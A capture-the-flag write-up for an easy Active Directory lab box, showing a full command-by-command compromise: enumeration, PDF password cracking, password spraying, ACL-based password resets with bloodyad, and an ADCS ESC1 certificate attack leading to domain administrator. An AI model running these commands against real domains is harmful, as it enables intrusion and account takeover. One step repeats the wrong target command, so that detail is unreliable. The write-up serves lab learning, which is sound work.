---
description: An easy Active Directory Box
cover: ../.gitbook/assets/welcome-cover.png
coverY: 0
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - active-directory
  - smb
  - pdf
  - generic-all
  - forcepasswordchange
  - esc-1
---

# Welcome

{% embed url="https://www.hacksmarter.org/courses/3d1021e5-39bf-41a6-8120-0d9b3e9c5431/" %}

## **Objective / Scope**

You are a member of the Hack Smarter Red Team. During a phishing engagement, you were able to retrieve credentials for the client's Active Directory environment. Use these credentials to enumerate the environment, elevate your privileges, and demonstrate impact for the client.

## Starting Credentials

```
e.hills:Il0vemyj0b2025!
```

## Enumeration

### Rustscan

```
rustscan -a 10.0.17.104 -- -sCV -p-
```

```
└─# rustscan -a 10.0.17.104 -- -sCV -p-
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
TCP handshake? More like a friendly high-five!

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.0.17.104:53
Open 10.0.17.104:88
Open 10.0.17.104:135
Open 10.0.17.104:139
Open 10.0.17.104:389
Open 10.0.17.104:445
Open 10.0.17.104:464
Open 10.0.17.104:593
Open 10.0.17.104:636
Open 10.0.17.104:3268
Open 10.0.17.104:3269
Open 10.0.17.104:3389
Open 10.0.17.104:5985
Open 10.0.17.104:9389
Open 10.0.17.104:49664
Open 10.0.17.104:49667
Open 10.0.17.104:49678
Open 10.0.17.104:49679
Open 10.0.17.104:49709
Open 10.0.17.104:49718
Open 10.0.17.104:49744
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-07 11:34:24Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-07T11:35:36+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T09:44:41
|_Not valid after:  2027-12-07T09:44:41
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-07T11:35:35+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T09:44:41
|_Not valid after:  2027-12-07T09:44:41
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-07T11:35:36+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T09:44:41
|_Not valid after:  2027-12-07T09:44:41
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-07T11:35:35+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T09:44:41
|_Not valid after:  2027-12-07T09:44:41
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: WELCOME
|   NetBIOS_Domain_Name: WELCOME
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: WELCOME.local
|   DNS_Computer_Name: DC01.WELCOME.local
|   DNS_Tree_Name: WELCOME.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-07T11:35:17+00:00
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Not valid before: 2026-12-06T09:53:41
|_Not valid after:  2027-06-07T09:53:41
|_ssl-date: 2026-12-07T11:35:35+00:00; -1s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49678/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49679/tcp open  msrpc         Microsoft Windows RPC
49709/tcp open  msrpc         Microsoft Windows RPC
49718/tcp open  msrpc         Microsoft Windows RPC
49744/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-12-07T11:35:18
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
```

* Sevices : `DNS , SMB , RPC , Kerberos , LDAP , RDP , MSRPC`
* Computer name : `DC01.Welcome.local`

### SMB

* First I updated `/etc/hosts` by generating `hosts file` using `nxc`

```
nxc smb 10.0.17.104 -u e.hills -p 'Il0vemyj0b2025!' --generate-hosts-file hosts.txt
```

```
└─# nxc smb 10.0.17.104 -u e.hills -p 'Il0vemyj0b2025!' --generate-hosts-file hosts.txt
SMB         10.0.17.104     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.17.104     445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!

└─# cat hosts.txt
10.0.17.104     DC01.WELCOME.local WELCOME.local DC01
```

* Next I enumerated `users` and export them to a `file`

```
nxc ldap 10.0.17.104 -u e.hills -p 'Il0vemyj0b2025!' --users-export users.txt
```

```
└─# nxc ldap 10.0.17.104 -u e.hills -p 'Il0vemyj0b2025!' --users-export users.txt
LDAP        10.0.17.104     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local) (signing:None) (channel binding:Never)
LDAP        10.0.17.104     389    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
LDAP        10.0.17.104     389    DC01             [*] Enumerated 11 domain users: WELCOME.local
LDAP        10.0.17.104     389    DC01             -Username-                    -Last PW Set-       -BadPW-  -Description-                                  
LDAP        10.0.17.104     389    DC01             Administrator                 2025-09-13 21:54:04 0        Built-in account for administering the computer/domain
LDAP        10.0.17.104     389    DC01             Guest                         <never>             1        Built-in account for guest access to the computer/domain
LDAP        10.0.17.104     389    DC01             krbtgt                        2025-09-13 22:10:39 1        Key Distribution Center Service Account        
LDAP        10.0.17.104     389    DC01             e.hills                       2025-09-14 02:11:15 1                                                       
LDAP        10.0.17.104     389    DC01             j.crickets                    2025-09-14 02:13:53 1                                                       
LDAP        10.0.17.104     389    DC01             e.blanch                      2025-09-14 02:19:13 1                                                       
LDAP        10.0.17.104     389    DC01             i.park                        2025-09-14 09:53:03 1        IT Intern                                      
LDAP        10.0.17.104     389    DC01             j.johnson                     2025-09-14 02:28:15 1                                                       
LDAP        10.0.17.104     389    DC01             a.harris                      2025-09-14 02:29:13 0                                                       
LDAP        10.0.17.104     389    DC01             svc_ca                        2025-09-14 05:49:35 0                                                       
LDAP        10.0.17.104     389    DC01             svc_web                       2025-09-14 03:10:40 1        Web Server in Progress                         
LDAP        10.0.17.104     389    DC01             [*] Writing 11 local users to users.txt
```

{% code title="users.txt" expandable="true" %}
```
Administrator
Guest
krbtgt
e.hills
j.crickets
e.blanch
i.park
j.johnson
a.harris
svc_ca
svc_web
```
{% endcode %}

* Next I enumerated `shares`

```
nxc smb 10.0.17.104 -u e.hills -p 'Il0vemyj0b2025!' --shares
```

```
└─# nxc smb 10.0.17.104 -u e.hills -p 'Il0vemyj0b2025!' --shares
SMB         10.0.17.104     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.17.104     445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
SMB         10.0.17.104     445    DC01             [*] Enumerated shares
SMB         10.0.17.104     445    DC01             Share           Permissions     Remark
SMB         10.0.17.104     445    DC01             -----           -----------     ------
SMB         10.0.17.104     445    DC01             ADMIN$                          Remote Admin
SMB         10.0.17.104     445    DC01             C$                              Default share
SMB         10.0.17.104     445    DC01             Human Resources READ
SMB         10.0.17.104     445    DC01             IPC$            READ            Remote IPC
SMB         10.0.17.104     445    DC01             NETLOGON        READ            Logon server share
SMB         10.0.17.104     445    DC01             SYSVOL          READ            Logon server share
```

* We see that we have an interesting share `Human Resources` which we have `read` access to
* Let’s see what is available in the share

```
└─# smbclient '//10.0.17.104/Human Resources' -U e.hills
```

```
└─# smbclient '//10.0.17.104/Human Resources' -U e.hills
Password for [WORKGROUP\e.hills]:
Try "help" to get a list of possible commands.
smb: \> prompt off
smb: \> recurse on
smb: \> mget *
getting file \Welcome 2025 Holiday Schedule.pdf of size 84715 as Welcome 2025 Holiday Schedule.pdf (58.3 KiloBytes/sec) (average 58.3 KiloBytes/sec)
getting file \Welcome Benefits.pdf of size 81466 as Welcome Benefits.pdf (78.0 KiloBytes/sec) (average 66.6 KiloBytes/sec)
getting file \Welcome Handbook Excerpts.pdf of size 82644 as Welcome Handbook Excerpts.pdf (85.1 KiloBytes/sec) (average 71.8 KiloBytes/sec)
getting file \Welcome Performance Review Guide.pdf of size 79823 as Welcome Performance Review Guide.pdf (73.7 KiloBytes/sec) (average 72.2 KiloBytes/sec)
getting file \Welcome Start Guide.pdf of size 89511 as Welcome Start Guide.pdf (82.1 KiloBytes/sec) (average 74.1 KiloBytes/sec)
smb: \> exit
```

* Only the file `Welcome start guide.pdf` is `password protected`

![Password Protected pdf -  Welcome start guide.pdf](<../.gitbook/assets/image (11).png>)

* Then i cracked the password using `john`

```
└─# pdf2john Welcome\ Start\ Guide.pdf > pdf.hash
```

```
└─# john pdf.hash -w=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (PDF, PDF encrypted document [MD5-RC4 / SHA2-AES 32/64])
Cost 1 (revision) is 4 for all loaded hashes
Cost 2 (key length) is 128 for all loaded hashes
Will run 32 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
<REDACTED>   (?)
1g 0:00:00:00 DONE (2026-12-07 15:52) 1.961g/s 1821Kp/s 1821Kc/s 1821KC/s i480669..hubby29
Use the "--show --format=PDF" options to display all of the cracked passwords reliably
Session completed
```

* Now i have opened the pdf with the cracked password
* The pdf contains a temporary password

![Welcome start guide pdf contents](<../.gitbook/assets/image 1 (10).png>)

Welcome start guide pdf contents

* I also collected `bloodhound` data using `nxc`

```
nxc ldap 10.0.17.104 -u e.hills -p 'Il0vemyj0b2025!' --bloodhound -c all
```

```
└─# nxc ldap 10.0.17.104 -u e.hills -p 'Il0vemyj0b2025!' --bloodhound -c all
LDAP        10.0.17.104     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local) (signing:None) (channel binding:Never)
LDAP        10.0.17.104     389    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
LDAP        10.0.17.104     389    DC01             Resolved collection methods: group, session, acl, objectprops, dcom, psremote, rdp, container, trusts, localadmin
LDAP        10.0.17.104     389    DC01             [-] Could not find a domain controller. Consider specifying a domain and/or DNS server.
```

## Access as a.harris

* Now i use that `temporary password` and spray it with the `users list` file we made earlier

```
nxc smb 10.0.17.104 -u users.txt  -p '<REDACTED>' --continue-on-success
```

```
  └─# nxc smb 10.0.17.104 -u users.txt  -p '<REDACTED>' --continue-on-success
SMB         10.0.17.104     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.17.104     445    DC01             [-] WELCOME.local\Administrator:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.0.17.104     445    DC01             [-] WELCOME.local\Guest:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.0.17.104     445    DC01             [-] WELCOME.local\krbtgt:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.0.17.104     445    DC01             [-] WELCOME.local\e.hills:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.0.17.104     445    DC01             [-] WELCOME.local\j.crickets:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.0.17.104     445    DC01             [-] WELCOME.local\e.blanch:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.0.17.104     445    DC01             [-] WELCOME.local\i.park:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.0.17.104     445    DC01             [-] WELCOME.local\j.johnson:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.0.17.104     445    DC01             [+] WELCOME.local\a.harris:<REDACTED>
SMB         10.0.17.104     445    DC01             [-] WELCOME.local\svc_ca:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.0.17.104     445    DC01             [-] WELCOME.local\svc_web:<REDACTED> STATUS_LOGON_FAILURE
```

* The password works for the user `a.harris`

### user.txt

* I used `evil-winrm` to get `shell` and grabbed the the `user.txt`

```
evil-winrm -i 10.0.17.104 -u a.harris -p '<REDACTED>'
```

```
└─# evil-winrm -i 10.0.17.104 -u a.harris -p '<REDACTED>'

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\a.harris\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\a.harris\Desktop> type user.txt
<REDACTED>
```

## Access as i.park

![a.harris a member of group HR which has Generic All perms over the user i.park](<../.gitbook/assets/image 2 (9).png>)

* The user `a.harris` is member of the group `HR` which has `Generic All` permission over the user `i.park`
* I used `bloodyad` to change the `i.park` password

```
bloodyad --host 10.0.17.104 -d welcome.local -u a.harris -p '<REDACTED>' set password i.park Password123#
```

```
└─# bloodyad --host 10.0.17.104 -d welcome.local -u a.harris -p '<REDACTED>' set password i.park Password123#
[+] Password changed successfully!
```

## Access as svc\_web

* I checked the outbound paths of the user `i.park`

![i.park a member of group HelpDesk which has ForceChangePassword perms over the user’s svc\_ca and svc\_web](<../.gitbook/assets/image 3 (8).png>)

* The user `i.park` is member of group `HelpDesk` which has `ForceChangePassword` permissions over two users `svc_web` and `svc_ca`
* I change the password the user `svc_web` to `Password123#`

```
bloodyad --host 10.0.17.104 -d welcome.local -u i.park -p 'Password123#' set password svc_web Password123#
```

```
└─# bloodyad --host 10.0.17.104 -d welcome.local -u i.park -p 'Password123#' set password svc_web Password123#
[+] Password changed successfully!
```

## Access as svc\_ca

* I skipped enumerting with the user `svc_web` and moved to `svc_ca` because based upon the username i think it’s somehow related to `certificate authority`
* First i used the perms from the user `i.park` to change the password of `svc_ca`

```
bloodyad --host 10.0.17.104 -d welcome.local -u i.park -p 'Password123#' set password svc_web Password123#
```

```
└─# bloodyad --host 10.0.17.104 -d welcome.local -u i.park -p 'Password123#' set password svc_web Password123#
[+] Password changed successfully!
```

## Access as administrator

* I ran `certipy-ad` using the `creds` of the user `svc_ca`

```
certipy-ad find -u svc_ca -p 'Password123#' -dc-ip 10.0.17.104 -vuln -stdout
```

```
└─# certipy-ad find -u svc_ca -p 'Password123#' -dc-ip 10.0.17.104 -vuln -stdout
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 17 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'WELCOME-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'WELCOME-CA'
[*] Checking web enrollment for CA 'WELCOME-CA' @ 'DC01.WELCOME.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : WELCOME-CA
    DNS Name                            : DC01.WELCOME.local
    Certificate Subject                 : CN=WELCOME-CA, DC=WELCOME, DC=local
    Certificate Serial Number           : 6E7A025A45F4E6A14E1F08B77737AFD9
    Certificate Validity Start          : 2025-09-13 16:39:33+00:00
    Certificate Validity End            : 2030-09-13 16:49:33+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : WELCOME.LOCAL\Administrators
      Access Rights
        ManageCa                        : WELCOME.LOCAL\Administrators
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        ManageCertificates              : WELCOME.LOCAL\Administrators
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Enroll                          : WELCOME.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : Welcome-Template
    Display Name                        : Welcome-Template
    Certificate Authorities             : WELCOME-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : PublishToDs
    Extended Key Usage                  : Server Authentication
                                          Client Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-09-14T03:12:52+00:00
    Template Last Modified              : 2025-10-30T02:19:35+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : WELCOME.LOCAL\svc ca
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : WELCOME.LOCAL\Administrator
        Full Control Principals         : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Owner Principals          : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Dacl Principals           : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Property Enroll           : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : WELCOME.LOCAL\svc ca
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
      ESC17                             : Enrollee supplies subject and template allows server authentication.
    [*] Remarks
      ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
```

* I also ran `certpy-ad` without `-stdout` to get `json` and `txt` output

```
certipy-ad find -u svc_ca -p 'Password123#' -dc-ip 10.0.17.104 -vuln
```

```
└─# certipy-ad find -u svc_ca -p 'Password123#' -dc-ip 10.0.17.104 -vuln
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 17 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'WELCOME-CA' via RRP
[*] Successfully retrieved CA configuration for 'WELCOME-CA'
[*] Checking web enrollment for CA 'WELCOME-CA' @ 'DC01.WELCOME.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20261207180240_Certipy.txt'
[*] Wrote text output to '20261207180240_Certipy.txt'
[*] Saving JSON output to '20261207180240_Certipy.json'
[*] Wrote JSON output to '20261207180240_Certipy.json
```

{% code title="20261207180240_Certipy.json" lineNumbers="true" expandable="true" %}
```json
{
  "Certificate Authorities": {
    "0": {
      "CA Name": "WELCOME-CA",
      "DNS Name": "DC01.WELCOME.local",
      "Certificate Subject": "CN=WELCOME-CA, DC=WELCOME, DC=local",
      "Certificate Serial Number": "6E7A025A45F4E6A14E1F08B77737AFD9",
      "Certificate Validity Start": "2025-09-13 16:39:33+00:00",
      "Certificate Validity End": "2030-09-13 16:49:33+00:00",
      "Web Enrollment": {
        "http": {
          "enabled": false
        },
        "https": {
          "enabled": false,
          "channel_binding": null
        }
      },
      "User Specified SAN": "Disabled",
      "Request Disposition": "Issue",
      "Enforce Encryption for Requests": "Enabled",
      "Active Policy": "CertificateAuthority_MicrosoftDefault.Policy",
      "Permissions": {
        "Owner": "WELCOME.LOCAL\\Administrators",
        "Access Rights": {
          "1": [
            "WELCOME.LOCAL\\Administrators",
            "WELCOME.LOCAL\\Domain Admins",
            "WELCOME.LOCAL\\Enterprise Admins"
          ],
          "2": [
            "WELCOME.LOCAL\\Administrators",
            "WELCOME.LOCAL\\Domain Admins",
            "WELCOME.LOCAL\\Enterprise Admins"
          ],
          "512": [
            "WELCOME.LOCAL\\Authenticated Users"
          ]
        }
      }
    }
  },
  "Certificate Templates": {
    "0": {
      "Template Name": "Welcome-Template",
      "Display Name": "Welcome-Template",
      "Certificate Authorities": [
        "WELCOME-CA"
      ],
      "Enabled": true,
      "Client Authentication": true,
      "Enrollment Agent": false,
      "Any Purpose": false,
      "Enrollee Supplies Subject": true,
      "Certificate Name Flag": [
        1
      ],
      "Enrollment Flag": [
        8
      ],
      "Extended Key Usage": [
        "Server Authentication",
        "Client Authentication"
      ],
      "Requires Manager Approval": false,
      "Requires Key Archival": false,
      "Authorized Signatures Required": 0,
      "Schema Version": 2,
      "Validity Period": "1 year",
      "Renewal Period": "6 weeks",
      "Minimum RSA Key Length": 2048,
      "Template Created": "2025-09-14 03:12:52+00:00",
      "Template Last Modified": "2025-10-30 02:19:35+00:00",
      "Permissions": {
        "Enrollment Permissions": {
          "Enrollment Rights": [
            "WELCOME.LOCAL\\svc ca",
            "WELCOME.LOCAL\\Domain Admins",
            "WELCOME.LOCAL\\Enterprise Admins"
          ]
        },
        "Object Control Permissions": {
          "Owner": "WELCOME.LOCAL\\Administrator",
          "Full Control Principals": [
            "WELCOME.LOCAL\\Domain Admins",
            "WELCOME.LOCAL\\Enterprise Admins"
          ],
          "Write Owner Principals": [
            "WELCOME.LOCAL\\Domain Admins",
            "WELCOME.LOCAL\\Enterprise Admins"
          ],
          "Write Dacl Principals": [
            "WELCOME.LOCAL\\Domain Admins",
            "WELCOME.LOCAL\\Enterprise Admins"
          ],
          "Write Property Enroll": [
            "WELCOME.LOCAL\\Domain Admins",
            "WELCOME.LOCAL\\Enterprise Admins"
          ]
        }
      },
      "[+] User Enrollable Principals": [
        "WELCOME.LOCAL\\svc ca"
      ],
      "[!] Vulnerabilities": {
        "ESC1": "Enrollee supplies subject and template allows client authentication.",
        "ESC17": "Enrollee supplies subject and template allows server authentication."
      },
      "[*] Remarks": {
        "ESC17": "Other prerequisites may be required for this to be exploitable. See the wiki for more details."
      }
    }
  }
}

```
{% endcode %}

* `ESC1` is confirmed
* Now I requested a `certificate` for the user `administrator` using `certipy-ad req`

```
certipy-ad req -u svc_ca@welcome.local -p 'Password123#' -dc-ip 10.0.17.104 -ca welcome-ca -template welcome-template -upn administrator@welcome.local -target dc01.welcome.local
```

```
└─# certipy-ad req -u svc_ca@welcome.local -p 'Password123#' -dc-ip 10.0.17.104 -ca welcome-ca -template welcome-template -upn administrator@welcome.local -target dc01.welcome.local
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@welcome.local'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

* I used `certpy-ad auth` to authenticate as the user `administrator` using the `certificate` and got `NTLM` hash of `administrator`

```
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.17.104
```

```
└─# certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.17.104
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@welcome.local'
[*] Using principal: 'administrator@welcome.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@welcome.local': <REDACTED>
```

### root.txt

* I used `evil-wrinrm` to get shell and grabbed `root.txt`

```
evil-winrm -i 10.0.17.104 -u administrator -H '<REDACTED'
```

```
└─# evil-winrm -i 10.0.17.104 -u administrator -H '<REDACTED'

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
<REDACTED>
```

<figure><img src="../.gitbook/assets/image (15).png" alt=""><figcaption></figcaption></figure>
